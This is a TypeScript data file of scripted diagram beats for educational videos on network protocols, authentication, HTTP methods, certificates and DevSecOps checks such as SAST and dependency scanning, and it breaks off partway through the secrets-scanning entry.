import { lessonPacks } from './lessons';

/**
 * Animated diagram scripts for the topic videos, keyed by topic name.
 *
 * cast:  the actors, drawn left to right (keep names short).
 * steps: one entry per step of the topic, in order: a short caption, then beats.
 *   [from, to, 'label']  a message travelling from one actor to another
 *   [at, 'label']        a note on one actor (something it does or holds)
 *   A label starting with '!' is a failure: the message is lost or rejected.
 *
 * Aim for 2–4 beats a step, with realistic detail: real hosts, ports, headers,
 * status codes, payloads and service names, so the video shows what actually
 * goes over the wire.
 */
export type Beat = [number, number, string] | [number, string];
export type VideoStep = [string, ...Beat[]];
export interface TopicVideo {
  cast: string[];
  steps: VideoStep[];
}

const coreEntries: Record<string, TopicVideo> = {
  // ───────────── Protocols ─────────────
  'HTTP / HTTPS': {
    cast: ['Browser', 'DNS', 'shop.com :443'],
    steps: [
      ['Connect, then secure with TLS', [0, 1, 'shop.com?'], [1, 0, '203.0.113.10'], [0, 2, 'TCP + TLS 1.3 hello'], [2, 0, 'cert for shop.com ✓']],
      ['Send the request', [0, 2, 'GET /home HTTP/2'], [0, 2, 'Cookie: sid=a8f3'], [0, 2, 'Accept: text/html']],
      ['Status code + content', [2, 'render home page'], [2, 0, '200 OK · text/html · 38 KB'], [0, 'parse HTML']],
      ['Fetch the rest the same way', [0, 2, 'GET /app.css'], [0, 2, 'GET /logo.png'], [2, 0, '200 OK ×2 (same connection)'], [0, 'page shown']],
    ],
  },
  'TCP': {
    cast: ['Laptop :51514', 'Server :443'],
    steps: [
      ['Three-way handshake', [0, 1, 'SYN seq=1000'], [1, 0, 'SYN-ACK seq=5000 ack=1001'], [0, 1, 'ACK ack=5001'], [0, 'ESTABLISHED']],
      ['Data goes out in numbered segments', [0, 'split 4 KB into 3 segments'], [0, 1, 'seg 1 (bytes 1–1460)'], [0, 1, 'seg 2 (1461–2920)'], [0, 1, 'seg 3 (2921–4096)']],
      ['Missing pieces are sent again', [1, '!seg 2 never arrived'], [1, 0, 'ACK 1461 (still want seg 2)'], [0, 1, 'seg 2 resent'], [1, 0, 'ACK 4097 ✓']],
      ['Reassembled in order', [1, 'order: 1 · 2 · 3'], [1, 'hand 4 KB to the app'], [0, 1, 'FIN (close)']],
    ],
  },
  'UDP': {
    cast: ['Game client', 'Network', 'Game server'],
    steps: [
      ['Hand over message + address', [0, 'pos x=12 y=40'], [0, 1, 'to 198.51.100.7:27015']],
      ['Sent at once, no handshake', [1, 2, 'datagram #881 (28 bytes)'], [1, 2, 'datagram #882'], [2, 'no connection setup']],
      ['Lost? Nobody resends it', [1, 2, '!datagram #883 lost'], [1, 2, 'datagram #884'], [2, 'no retransmit']],
      ['The app copes with the gap', [2, 'skip #883'], [2, 'predict movement'], [2, 0, 'world state 60×/s']],
    ],
  },
  'WebSocket': {
    cast: ['Browser', 'chat.example.com'],
    steps: [
      ['Ask to upgrade', [0, 1, 'GET /ws HTTP/1.1'], [0, 1, 'Upgrade: websocket'], [0, 1, 'Sec-WebSocket-Key: dGhl…']],
      ['Server agrees', [1, 0, '101 Switching Protocols'], [1, 0, 'Sec-WebSocket-Accept: s3pP…']],
      ['One connection, kept open', [0, 'wss:// open'], [1, 'open · 1 of 40k sockets'], [1, 0, 'ping (every 30 s)'], [0, 1, 'pong']],
      ['Either side sends any time', [1, 0, '{"type":"msg","from":"Ravi"}'], [0, 1, '{"type":"typing"}'], [1, 0, '{"type":"read","id":77}']],
    ],
  },
  'gRPC': {
    cast: ['users.proto', 'Orders svc', 'Users svc'],
    steps: [
      ['Describe the service once', [0, 'rpc GetUser(GetUserReq)'], [0, 'returns (User)'], [0, 'message User {id, name}']],
      ['Generate code for both sides', [0, 1, 'protoc → Go client stub'], [0, 2, 'protoc → Java server stub']],
      ['Call it like a local function', [1, 'client.GetUser({id: 42})'], [1, 2, 'HTTP/2 POST /Users/GetUser'], [1, 2, 'protobuf · 9 bytes']],
      ['Result comes back the same way', [2, 'load user 42'], [2, 1, 'User{id:42, name:"Ana"}'], [2, 1, 'grpc-status: 0 (OK)']],
    ],
  },
  'DNS': {
    cast: ['Laptop', 'Resolver 8.8.8.8', 'Root', '.com TLD', 'ns1.example'],
    steps: [
      ['Check the local cache', [0, 'cache: example.com? no'], [0, '/etc/hosts? no']],
      ['Ask a resolver', [0, 1, 'A example.com? (UDP :53)'], [1, 'not in cache']],
      ['Root → .com → name server', [1, 2, 'example.com?'], [2, 1, 'ask a.gtld-servers.net'], [1, 3, 'example.com?'], [3, 1, 'ask ns1.example']],
      ['Answer, cached on the way', [1, 4, 'A example.com?'], [4, 1, '93.184.216.34 TTL 3600'], [1, 0, '93.184.216.34'], [0, 'cached 1 h']],
    ],
  },
  'SSH': {
    cast: ['You (ssh)', 'web-1 :22'],
    steps: [
      ['Connect on port 22', [0, 1, 'ssh deploy@web-1'], [1, 0, 'SSH-2.0-OpenSSH_9.6']],
      ['Server proves who it is', [1, 0, 'host key ED25519 SHA256:x7Q…'], [0, 'not in known_hosts'], [0, 'trust it? yes → saved']],
      ['Agree on session keys', [0, 1, 'curve25519 key share'], [1, 0, 'curve25519 key share'], [0, 'session key: aes256-gcm']],
      ['Log in with your key', [0, 1, 'user deploy, key id_ed25519'], [1, 'check authorized_keys ✓'], [1, 0, 'deploy@web-1:~$']],
    ],
  },
  'FTP / SFTP': {
    cast: ['Client', 'sftp.partner.com'],
    steps: [
      ['Connect: 21 (FTP) or 22 (SFTP)', [0, 1, 'sftp -i key.pem acme@…:22'], [1, 0, 'host key ✓']],
      ['Log in', [0, 1, 'user acme + SSH key'], [1, 'chroot /home/acme'], [1, 0, 'sftp>']],
      ['Browse, upload, download', [0, 1, 'ls /inbound'], [0, 1, 'put invoices_0412.csv'], [1, 0, 'get /outbound/report.pdf']],
      ['SFTP encrypts it all; FTP doesn\'t', [0, 1, '🔒 SFTP: everything encrypted'], [0, 1, '!FTP: PASS hunter2 in clear'], [1, 'FTP: anyone can sniff it']],
    ],
  },
  'SMTP': {
    cast: ['Outlook', 'smtp.acme.com', 'DNS', 'gmail-smtp-in', 'Ravi (Gmail)'],
    steps: [
      ['Hand the message over', [0, 1, 'AUTH + STARTTLS :587'], [0, 1, 'MAIL FROM:<ana@acme.com>'], [0, 1, 'RCPT TO:<ravi@gmail.com>']],
      ['Look up their mail server', [1, 2, 'MX gmail.com?'], [2, 1, 'gmail-smtp-in.l.google.com'], [1, 'sign with DKIM']],
      ['Deliver it', [1, 3, 'SMTP :25 + TLS · DATA'], [3, 'SPF ✓ DKIM ✓ DMARC ✓'], [3, 1, '250 OK queued']],
      ['Read later with IMAP', [4, 3, 'IMAP :993 any new mail?'], [3, 4, '1 new: "Q3 report"']],
    ],
  },
  'MQTT': {
    cast: ['Temp sensor', 'Mosquitto :1883', 'Mobile app', 'Wall display'],
    steps: [
      ['Everyone connects to the broker', [0, 1, 'CONNECT id=sensor-7'], [2, 1, 'SUBSCRIBE home/+/temp'], [3, 1, 'SUBSCRIBE home/kitchen/#']],
      ['Publish to a topic', [0, 1, 'PUBLISH home/kitchen/temp'], [0, 1, 'payload 21.5 · QoS 1'], [1, 0, 'PUBACK']],
      ['Broker forwards to subscribers', [1, 2, 'home/kitchen/temp 21.5'], [1, 3, 'home/kitchen/temp 21.5'], [1, 'retained for new subscribers']],
      ['Senders and receivers stay apart', [0, '!battery dies (offline)'], [1, 3, 'last will: sensor-7 offline'], [2, 'still subscribed']],
    ],
  },
  'QUIC / HTTP/3': {
    cast: ['Phone', 'Network', 'cdn.example.com'],
    steps: [
      ['Connect + encrypt in one trip', [0, 2, 'Initial: hello + TLS 1.3 keys'], [2, 0, 'hello + cert + first data'], [0, '1 round trip (0-RTT on return)']],
      ['Over UDP, made reliable by QUIC', [0, 1, 'UDP :443 packets'], [1, 2, 'QUIC acks + retransmits'], [2, 'reliability in QUIC, not TCP']],
      ['A loss delays only its stream', [2, 0, 'stream 1: HTML ✓'], [2, 0, '!stream 2: image packet lost'], [2, 0, 'stream 3: CSS ✓ (not blocked)']],
      ['Survives a network change', [0, 'Wi-Fi → 5G (new IP)'], [0, 2, 'same connection ID 0x8c1f'], [2, 0, 'continues, no new handshake']],
    ],
  },
  'TLS / SSL': {
    cast: ['Browser', 'bank.com'],
    steps: [
      ['Client hello', [0, 1, 'ClientHello TLS 1.3'], [0, 1, 'ciphers: AES-GCM, ChaCha20'], [0, 1, 'SNI: bank.com · key share']],
      ['Server picks + sends certificate', [1, 0, 'ServerHello: AES_128_GCM'], [1, 0, 'certificate chain'], [1, 0, 'signature with private key']],
      ['Check the certificate', [0, 'name = bank.com ✓'], [0, 'not expired ✓'], [0, 'chain → trusted root ✓']],
      ['Shared key, then all encrypted', [0, 'derive session keys (ECDHE)'], [0, 1, 'Finished'], [1, 0, 'Finished'], [0, 1, '🔒 GET /accounts']],
    ],
  },

  // ───────────── Authentication ─────────────
  'Basic Auth': {
    cast: ['curl', 'api.internal'],
    steps: [
      ['Join username and password', [0, 'user: ana'], [0, 'password: s3cret'], [0, 'joined → ana:s3cret']],
      ['Base64 into a header', [0, 'base64 → YW5hOnMzY3JldA=='], [0, 1, 'Authorization: Basic YW5h…'], [0, 'only safe over HTTPS']],
      ['Checked on every request', [1, 'decode → ana / s3cret'], [1, 'bcrypt check ✓'], [1, 0, '200 OK'], [0, 1, 'next call: same header again']],
    ],
  },
  'API Key': {
    cast: ['Stripe dashboard', 'Your backend', 'api.stripe.com'],
    steps: [
      ['Create a key', [0, 'create secret key'], [0, 1, 'sk_live_51Hx…9f2'], [1, 'store in env STRIPE_KEY']],
      ['Send it with every request', [1, 2, 'POST /v1/charges'], [1, 2, 'Authorization: Bearer sk_live…']],
      ['Identify the app, apply limits', [2, 'key → account acct_1Acme'], [2, 'rate limit 100 req/s ✓'], [2, 1, '200 OK ch_3Nx…']],
      ['Leaked? Revoke and replace', [1, '!key pushed to public GitHub'], [0, 'roll key → old one revoked'], [0, 1, 'new sk_live_51Hy…'], [1, 2, '!old key → 401']],
    ],
  },
  'Bearer Token / JWT': {
    cast: ['Mobile app', 'auth.acme.com', 'api.acme.com'],
    steps: [
      ['Log in', [0, 1, 'POST /login {email, password}'], [1, 'check password ✓']],
      ['Get a signed token', [1, '{sub: 42, role: user, exp: +15 min}'], [1, 'sign RS256 with private key'], [1, 0, 'eyJhbGciOiJSUzI1NiJ9…']],
      ['Send it with each request', [0, 2, 'GET /orders'], [0, 2, 'Authorization: Bearer eyJ…']],
      ['Check signature + expiry', [2, 'verify with public key (JWKS) ✓'], [2, 'exp not passed ✓'], [2, 0, '200 OK [orders for 42]']],
    ],
  },
  'OAuth 2.0': {
    cast: ['You', 'Calendly', 'accounts.google', 'Calendar API'],
    steps: [
      ['App sends you to log in', [0, 1, 'Connect Google Calendar'], [1, 0, '302 → accounts.google.com'], [0, 2, 'client_id, scope=calendar.read']],
      ['Approve the access', [2, 0, 'Calendly wants: view calendar'], [0, 2, 'Allow'], [2, 0, '302 → callback?code=4/0Ad…']],
      ['Code → access token', [0, 1, 'callback?code=4/0Ad…'], [1, 2, 'POST /token code + secret'], [2, 1, 'access_token (1 h) + refresh']],
      ['Call the API within limits', [1, 3, 'GET /calendars/primary/events'], [1, 3, 'Bearer ya29.a0…'], [3, 1, '200 OK · 12 events'], [3, '!POST /events → 403 (read only)']],
    ],
  },
  'OpenID Connect': {
    cast: ['You', 'Notion', 'Google (IdP)'],
    steps: [
      ['OAuth, plus "openid"', [0, 1, 'Sign in with Google'], [1, 2, 'scope=openid email profile'], [0, 2, 'log in + consent']],
      ['Two tokens come back', [2, 1, 'access_token (call APIs)'], [2, 1, 'id_token (who logged in)']],
      ['ID token says who you are', [1, 'sub: 1098…  email: ana@x.com'], [1, 'iss: accounts.google.com'], [1, 'aud: notion-client-id']],
      ['Verify and log in', [1, 'signature (Google JWKS) ✓'], [1, 'aud + exp + nonce ✓'], [1, 0, 'Welcome, Ana']],
    ],
  },
  'SAML': {
    cast: ['You', 'Salesforce (SP)', 'Okta (IdP)'],
    steps: [
      ['Open the work app', [0, 1, 'open acme.my.salesforce.com'], [1, 'no session yet']],
      ['Redirected to company login', [1, 0, 'redirect + SAMLRequest'], [0, 2, 'SAMLRequest (base64 XML)']],
      ['Signed XML assertion', [0, 2, 'password + Okta Verify push'], [2, 'build assertion: ana@acme.com'], [2, 0, 'POST form: SAMLResponse'], [0, 1, 'SAMLResponse (signed)']],
      ['Checked — you\'re in', [1, 'signature (Okta cert) ✓'], [1, 'audience + time window ✓'], [1, 0, 'session cookie · logged in']],
    ],
  },
  'Session-based (Cookies)': {
    cast: ['Browser', 'Web app', 'Redis sessions'],
    steps: [
      ['Log in', [0, 1, 'POST /login {email, password}'], [1, 'password hash ✓']],
      ['Session saved, ID in a cookie', [1, 2, 'SET sess:a8f3 {user: 42} EX 3600'], [1, 0, 'Set-Cookie: sid=a8f3'], [0, 'HttpOnly · Secure · SameSite']],
      ['Cookie goes with every request', [0, 1, 'GET /cart'], [0, 1, 'Cookie: sid=a8f3']],
      ['Look it up; logout deletes it', [1, 2, 'GET sess:a8f3'], [2, 1, '{user: 42}'], [0, 1, 'POST /logout'], [1, 2, 'DEL sess:a8f3']],
    ],
  },
  'Mutual TLS (mTLS)': {
    cast: ['payments svc', 'ledger svc', 'Internal CA'],
    steps: [
      ['Server shows its certificate', [0, 1, 'ClientHello'], [1, 0, 'cert CN=ledger.internal']],
      ['Server asks for one back', [1, 0, 'CertificateRequest'], [0, 1, 'cert CN=payments.internal'], [0, 1, 'signed with its private key']],
      ['Both check against the CA', [0, 2, 'ledger cert signed by you? ✓'], [1, 2, 'payments cert signed by you? ✓'], [1, 'allow-list: payments ✓']],
      ['Both pass → encrypted link', [0, 1, '🔒 POST /entries'], [1, 0, '🔒 201 Created'], [1, '!unknown cert → rejected']],
    ],
  },
  'HMAC Signature': {
    cast: ['GitHub', 'Your webhook'],
    steps: [
      ['Share a secret in advance', [0, 'webhook secret: whsec_k9…'], [1, 'same secret in env var']],
      ['Sign the content', [0, 'HMAC-SHA256(body, secret)'], [0, 1, 'POST /hooks {push event}'], [0, 1, 'X-Hub-Signature-256: 7c1e…']],
      ['Recompute on arrival', [1, 'HMAC-SHA256(raw body, secret)'], [1, '= 7c1e…']],
      ['Match = genuine and unchanged', [1, 'constant-time compare ✓'], [1, 0, '200 OK'], [0, 1, '!forged body → 401 mismatch']],
    ],
  },
  'Multi-Factor Authentication (MFA)': {
    cast: ['You', 'login.acme.com', 'Authenticator'],
    steps: [
      ['Something you know', [0, 1, 'ana@acme.com + password'], [1, 'password ✓ (factor 1)']],
      ['A second proof', [1, 0, 'enter your 6-digit code'], [2, 'TOTP from shared seed'], [2, 0, '482 913 (valid 30 s)']],
      ['Then you\'re in', [0, 1, '482 913'], [1, 'code ✓ (factor 2)'], [1, 0, 'logged in']],
      ['A stolen password isn\'t enough', [1, 'attacker: right password'], [1, '!no code → denied'], [1, 0, 'alert: blocked sign-in']],
    ],
  },

  // ───────────── HTTP methods ─────────────
  'GET': {
    cast: ['Browser', 'API server', 'PostgreSQL'],
    steps: [
      ['Ask for a resource', [0, 1, 'GET /api/users/123'], [0, 1, 'Accept: application/json']],
      ['Look it up', [1, 2, 'SELECT * FROM users WHERE id=123'], [2, 1, '1 row'], [1, 'serialize to JSON']],
      ['200 with data, or 404', [1, 0, '200 OK {"id":123,"name":"Ana"}'], [0, 1, 'GET /api/users/999'], [1, 0, '!404 Not Found']],
    ],
  },
  'POST': {
    cast: ['Checkout page', 'Orders API', 'PostgreSQL'],
    steps: [
      ['Send new data in the body', [0, 1, 'POST /api/orders'], [0, 1, '{"sku":"TS-01","qty":2}'], [0, 1, 'Idempotency-Key: 7f3c']],
      ['Validate and create', [1, 'qty > 0 ✓ sku exists ✓'], [1, 2, 'INSERT INTO orders …'], [2, 1, 'id = 981']],
      ['201 Created', [1, 0, '201 Created'], [1, 0, 'Location: /api/orders/981'], [0, 'show "Order #981 placed"']],
    ],
  },
  'PUT': {
    cast: ['Admin UI', 'Users API', 'Database'],
    steps: [
      ['Send the complete resource', [0, 1, 'PUT /api/users/123'], [0, 1, '{name, email, plan} (all fields)']],
      ['Replace it exactly', [1, 2, 'replace row 123 with body'], [2, 'fields not sent → reset'], [2, 1, 'saved']],
      ['Done', [1, 0, '200 OK {full user}'], [0, 1, 'same PUT again'], [1, 0, '200 OK (same result)']],
    ],
  },
  'PATCH': {
    cast: ['Settings page', 'Users API', 'Database'],
    steps: [
      ['Send only what changes', [0, 1, 'PATCH /api/users/123'], [0, 1, '{"email":"new@x.io"}']],
      ['Update just those fields', [1, 2, 'UPDATE users SET email=…'], [2, 'name, plan untouched'], [2, 1, '1 row updated']],
      ['Done', [1, 0, '200 OK {"id":123,"email":"new@x.io"}'], [0, 'show "Email updated"']],
    ],
  },
  'DELETE': {
    cast: ['Admin UI', 'Files API', 'S3 + DB'],
    steps: [
      ['Ask to delete', [0, 1, 'DELETE /api/files/88'], [0, 1, 'Authorization: Bearer …'], [1, 'is owner? ✓']],
      ['Remove it', [1, 2, 'DELETE row 88'], [1, 2, 'delete s3://docs/88.pdf'], [2, 1, 'deleted']],
      ['Gone (again = 404, same end)', [1, 0, '204 No Content'], [0, 1, 'DELETE /api/files/88 (retry)'], [1, 0, '404 — still gone, no harm']],
    ],
  },
  'HEAD': {
    cast: ['Downloader', 'cdn.example.com'],
    steps: [
      ['Ask for headers only', [0, 1, 'HEAD /releases/app-2.4.zip'], [1, 'same checks as GET']],
      ['Same as GET, minus the body', [1, 0, '200 OK · no body'], [1, 0, 'Content-Length: 148 MB'], [1, 0, 'ETag "v2.4" · Last-Modified: Mon']],
      ['Decide without downloading', [0, 'local ETag "v2.4" = same'], [0, 'skip the 148 MB download'], [0, 'disk space check ✓']],
    ],
  },
  'OPTIONS': {
    cast: ['app.acme.com JS', 'Browser', 'api.acme.com'],
    steps: [
      ['Frontend wants to PUT', [0, 1, 'fetch(PUT api.acme.com/items/7)'], [1, 'different origin → check first']],
      ['Browser asks first', [1, 2, 'OPTIONS /items/7'], [1, 2, 'Origin: https://app.acme.com'], [1, 2, 'Access-Control-Request-Method: PUT']],
      ['API lists what it allows', [2, 1, '204 No Content'], [2, 1, 'Allow-Origin: https://app.acme.com'], [2, 1, 'Allow-Methods: GET, PUT']],
      ['Allowed → real request', [1, 2, 'PUT /items/7 {…}'], [2, 1, '200 OK'], [1, 0, 'response delivered to JS']],
    ],
  },
  'TRACE': {
    cast: ['curl', 'Nginx proxy', 'App server'],
    steps: [
      ['Send a TRACE', [0, 1, 'TRACE /debug'], [1, 'adds Via: 1.1 nginx'], [1, 2, 'TRACE /debug + Via + X-Fwd-For']],
      ['Echoed back as received', [2, 1, '200 message/http (echo)'], [1, 0, 'request exactly as received']],
      ['Spot what proxies changed', [0, 'diff: Via + X-Forwarded-For added'], [0, '!usually disabled in production']],
    ],
  },
  'CONNECT': {
    cast: ['Laptop', 'Corp proxy :3128', 'github.com :443'],
    steps: [
      ['Ask for a tunnel', [0, 1, 'CONNECT github.com:443'], [0, 1, 'Proxy-Authorization: Basic …'], [1, 'policy: github.com allowed ✓']],
      ['Proxy opens it', [1, 2, 'TCP connect :443'], [1, 0, '200 Connection Established']],
      ['TLS through the tunnel', [0, 2, 'ClientHello (SNI github.com)'], [2, 0, 'cert github.com'], [0, 'cert ✓ · session keys']],
      ['Proxy can\'t read the data', [0, 2, '🔒 git push (encrypted)'], [1, 'sees bytes + host name only'], [2, 0, '🔒 response']],
    ],
  },

  // ───────────── Certificates ─────────────
  'X.509 Certificate': {
    cast: ['Certificate', 'Issuer CA', 'Browser'],
    steps: [
      ['What it contains', [0, 'Subject: CN=shop.com'], [0, 'Public key: EC P-256'], [0, 'Valid: 1 Mar → 30 May'], [0, 'Issuer: R11']],
      ['Issuer signs it', [1, 'hash the cert fields'], [1, 0, 'signature (CA private key)']],
      ['Anyone can verify', [2, 1, "fetch issuer's public key"], [2, 'signature ✓ → untouched'], [2, '!1 byte changed → invalid']],
    ],
  },
  'Certificate Authority (CA)': {
    cast: ['shop.com admin', 'DigiCert (CA)', 'DNS'],
    steps: [
      ['Send a CSR', [0, 'openssl req -new …'], [0, 1, 'CSR: CN=shop.com + public key']],
      ['Prove you control the domain', [1, 0, 'add TXT _dnsauth = x7Q9'], [0, 2, 'TXT _dnsauth.shop.com x7Q9'], [1, 2, 'lookup TXT ✓']],
      ['Sometimes: verify the company', [1, 'OV: check business registry'], [1, 'call the listed phone ✓']],
      ['Signed and issued', [1, 'sign with intermediate CA'], [1, 0, 'shop.com.crt + chain'], [1, 'log in public CT logs']],
    ],
  },
  'Certificate Chain': {
    cast: ['shop.com server', 'Browser', 'OS trust store'],
    steps: [
      ['Send cert + intermediate', [0, 1, 'leaf: shop.com'], [0, 1, 'intermediate: R11']],
      ['Leaf signed by intermediate?', [1, 'leaf.issuer = R11 ✓'], [1, "R11's key verifies leaf ✓"]],
      ['Intermediate signed by a root?', [1, 'R11.issuer = ISRG Root X1'], [1, "root's key verifies R11 ✓"]],
      ['Root trusted → chain trusted', [1, 2, 'ISRG Root X1 trusted?'], [2, 1, 'yes, built in ✓'], [1, 'padlock shown 🔒']],
    ],
  },
  'Root Certificate': {
    cast: ['ISRG Root X1', 'Mozilla / Apple', 'Intermediate R11'],
    steps: [
      ['Signs its own certificate', [0, 'issuer = subject = itself'], [0, 'valid for 20+ years']],
      ['Audited, then trusted', [0, 1, 'WebTrust audit report'], [1, 'review + public discussion'], [1, 'ship in Firefox/iOS trust store']],
      ['Key kept offline', [0, 'key in offline HSM vault 🔒'], [0, 2, 'signing ceremony: sign R11'], [2, 'R11 signs websites daily']],
    ],
  },
  'Intermediate Certificate': {
    cast: ['Root (offline)', 'Intermediate R11', 'shop.com'],
    steps: [
      ['Root signs the intermediate', [0, 1, 'signed: R11 (5 years)'], [0, 'back into the vault']],
      ['Intermediate signs websites', [1, 2, 'shop.com cert (90 days)'], [1, 'thousands of certs per hour']],
      ['Sites send it along', [2, 'nginx: fullchain.pem'], [2, 'leaf + R11 in the handshake']],
      ['Compromised? Revoke only it', [1, '!R11 key compromised'], [0, 'revoke R11, sign R12'], [2, 'reissue under R12']],
    ],
  },
  'CSR (Certificate Signing Request)': {
    cast: ['Your server', 'CA (DigiCert)'],
    steps: [
      ['Generate a key pair', [0, 'openssl genpkey EC P-256'], [0, 'shop.key 🔒 (stays here)']],
      ['Create the CSR', [0, 'openssl req -new -key shop.key'], [0, 'CN=shop.com · SAN www.shop.com'], [0, 'signed with shop.key']],
      ['Send only the CSR', [0, 1, 'shop.csr (public key only)'], [1, 'CSR signature ✓']],
      ['Get the matching certificate', [1, 0, 'shop.com.crt'], [0, 'cert key = shop.key ✓'], [0, 'install + reload nginx']],
    ],
  },
  'Self-Signed Certificate': {
    cast: ['Dev laptop', 'Browser'],
    steps: [
      ['Generate a key pair', [0, 'openssl req -x509 -newkey rsa:2048'], [0, 'dev.key + dev.crt']],
      ['Sign your own certificate', [0, 'issuer = subject = localhost'], [0, 'no CA involved']],
      ['Browser can\'t trust it', [0, 1, 'https://localhost:8443'], [1, '!NET::ERR_CERT_AUTHORITY_INVALID'], [1, 'trust manually (mkcert) → ok']],
    ],
  },
  'SAN (Subject Alternative Name)': {
    cast: ['You', "Let's Encrypt", 'Browser'],
    steps: [
      ['List every name', [0, 1, 'shop.com, www.shop.com'], [0, 1, 'api.shop.com']],
      ['Prove each one', [1, 'challenge shop.com ✓'], [1, 'challenge www ✓'], [1, 'challenge api ✓']],
      ['Names go in the SAN field', [1, 0, 'cert SAN: 3 DNS names'], [0, 'one cert on all 3 sites']],
      ['Valid on any listed name', [2, 'api.shop.com ✓'], [2, 'www.shop.com ✓'], [2, '!blog.shop.com → name mismatch']],
    ],
  },
  'Wildcard Certificate': {
    cast: ['You', 'CA', 'DNS', 'Browser'],
    steps: [
      ['Request *.example.com', [0, 1, 'order: *.example.com'], [1, 'wildcards need DNS-01']],
      ['Prove it via DNS', [1, 0, 'set TXT _acme-challenge'], [0, 2, 'TXT _acme-challenge = gfj9…'], [1, 2, 'lookup ✓ → issue']],
      ['Any one-level subdomain', [3, 'app.example.com ✓'], [3, 'api.example.com ✓'], [3, 'new-thing.example.com ✓']],
      ['Not the apex, not deeper', [3, '!example.com ✗ (add SAN)'], [3, '!eu.api.example.com ✗']],
    ],
  },
  'Certificate Pinning': {
    cast: ['Banking app', 'api.bank.com', 'Attacker proxy'],
    steps: [
      ['Build the key into the app', [0, 'pin: sha256/3fA9…= (SPKI)'], [0, 'backup pin: sha256/Qx2…=']],
      ['Normal checks', [1, 0, 'cert chain'], [0, 'chain ✓ name ✓ dates ✓']],
      ['Compare with the pin', [0, 'hash(server key) = 3fA9… ✓'], [0, 1, '🔒 GET /balance']],
      ['Mismatch → refuse', [2, 0, 'valid cert from rogue CA'], [0, '!hash ≠ pin → abort'], [0, 'report pin failure']],
    ],
  },
  'OCSP / CRL': {
    cast: ['CA', 'shop.com server', 'Browser'],
    steps: [
      ['Key leaked → revoke', [1, '!private key leaked'], [1, 0, 'revoke serial 0x8812'], [0, 'marked revoked']],
      ['CRL: download the list', [2, 0, 'GET r11.crl'], [0, 2, 'revoked: 0x8812, 0x77a… (2 MB)']],
      ['OCSP: ask about one cert', [2, 0, 'OCSP: status of 0x5531?'], [0, 2, 'good (signed, 7 days)']],
      ['Stapling: server brings the answer', [1, 0, 'OCSP status of my cert?'], [0, 1, 'good (signed)'], [1, 2, 'cert + stapled OCSP']],
    ],
  },
  'ACME / Let’s Encrypt': {
    cast: ['Certbot', "Let's Encrypt", 'shop.com :80'],
    steps: [
      ['Create an account', [0, 'generate account key'], [0, 1, 'newAccount (email, ToS)']],
      ['Request a certificate', [0, 1, 'newOrder: shop.com'], [1, 0, 'challenge http-01 token aB3x']],
      ['Pass a challenge automatically', [0, 2, 'serve /.well-known/…/aB3x'], [1, 2, 'GET …/aB3x'], [2, 1, 'token ✓']],
      ['Issued, then auto-renewed', [0, 1, 'finalize + CSR'], [1, 0, 'cert valid 90 days'], [0, 'systemd timer: renew at day 60']],
    ],
  },
  'Certificate Expiration & Renewal': {
    cast: ['Certificate', 'Prometheus', 'cert-manager', 'Ingress'],
    steps: [
      ['Every cert has an end date', [0, 'notAfter: 12 Mar 2027'], [1, 0, 'probe_ssl_earliest_expiry']],
      ['Alert weeks before', [1, '!expires in 21 days'], [1, 2, 'alert → #platform-oncall']],
      ['Get a new one', [2, 'renew 30 days before expiry'], [2, 'ACME order ✓ new notAfter 10 Jun']],
      ['Install + reload', [2, 3, 'update secret tls-shop'], [3, 'hot reload, no downtime'], [3, '!missed → ERR_CERT_DATE_INVALID']],
    ],
  },
  'Private Key': {
    cast: ['Key Vault / HSM', 'Certificate', 'Browser'],
    steps: [
      ['Generate the key pair', [0, 'generate EC P-256 in HSM'], [0, 'private key non-exportable 🔒']],
      ['Public key in the cert; private stays', [0, 1, 'public key → CSR → cert'], [0, 'private never leaves the HSM']],
      ['Prove ownership in TLS', [2, 0, 'handshake transcript'], [0, 'sign with private key'], [0, 2, 'CertificateVerify ✓']],
      ['Exposed? Revoke + replace', [0, '!key found in a git repo'], [1, 'revoke old cert'], [0, 'new key → new cert → deploy']],
    ],
  },

  // ───────────── DevSecOps ─────────────
  'Shift Left': {
    cast: ['Developer', 'Pull request', 'CI pipeline', 'Production'],
    steps: [
      ['Agree on the rules', [2, 'block: critical CVEs, leaked secrets'], [2, 'warn: medium findings']],
      ['Fast checks on every PR', [0, 1, 'feat: payment export'], [1, 2, 'run SAST + secrets + SCA'], [2, 1, '!lodash 4.17.15 · CVE-2020-8203']],
      ['Deeper checks before release', [0, 1, 'bump lodash → 4.17.21'], [2, 'DAST on staging · 12 min'], [2, 3, 'release v2.4 ✓']],
      ['Measure, then move earlier', [2, 'fixed in PR: 41 · in prod: 2'], [0, 'IDE plugin flags issues while typing']],
    ],
  },
  'Threat Modeling': {
    cast: ['Team', 'Diagram', 'Risk list', 'Backlog'],
    steps: [
      ['Draw the system', [0, 1, 'browser → API → S3 uploads'], [1, 'trust boundary: internet ↔ API']],
      ['Ask what could go wrong', [0, 2, 'spoofing: stolen session'], [0, 2, 'tampering: malicious file'], [0, 2, 'denial: 5 GB uploads']],
      ['Rank by risk', [2, 'malicious file: HIGH'], [2, 'huge uploads: MEDIUM']],
      ['Turn fixes into work', [2, 3, 'SEC-12 malware scan on upload'], [2, 3, 'SEC-13 max 25 MB'], [0, 'review again on redesign']],
    ],
  },
  'SAST (Static Code Scanning)': {
    cast: ['Developer', 'Semgrep', 'Pull request'],
    steps: [
      ['Scan on every change', [0, 2, 'push: orders.py'], [2, 1, 'scan changed files']],
      ['Follow the data', [1, 'request.args["id"]'], [1, '→ f"SELECT … WHERE id={id}"'], [1, '!SQL injection path']],
      ['Report the finding', [1, 2, '!HIGH · orders.py:42 · CWE-89']],
      ['Fix and pass', [0, 2, 'cursor.execute(sql, (id,))'], [1, 2, '0 findings ✓']],
    ],
  },
  'Dependency Scanning (SCA)': {
    cast: ['package-lock', 'Scanner', 'CVE database', 'Bot'],
    steps: [
      ['List every library', [0, 1, '1,284 packages (38 direct)'], [1, 'includes deps of deps']],
      ['Check for known holes', [1, 2, 'log4j-core 2.14.1?'], [2, 1, '!CVE-2021-44228 · CVSS 10.0']],
      ['Report the fix', [1, 'fixed in 2.17.1'], [1, 'used by 6 services']],
      ['Upgrade automatically', [3, 'PR: bump log4j-core → 2.17.1'], [1, 3, 'tests pass ✓'], [3, 'merged + deployed']],
    ],
  },
  'Secrets Scanning': {
    cast: ['Developer', 'gitleaks', 'GitHub', 'Vault'],
    steps: [
      ['Check before commit', [0, 1, 'git commit -m "export job"'], [1, 'pre-commit hook runs']],
      ['Spot what looks like a key', [1, 'config.py:7 AKIA… (AWS key)'], [1, 'high-entropy string']],
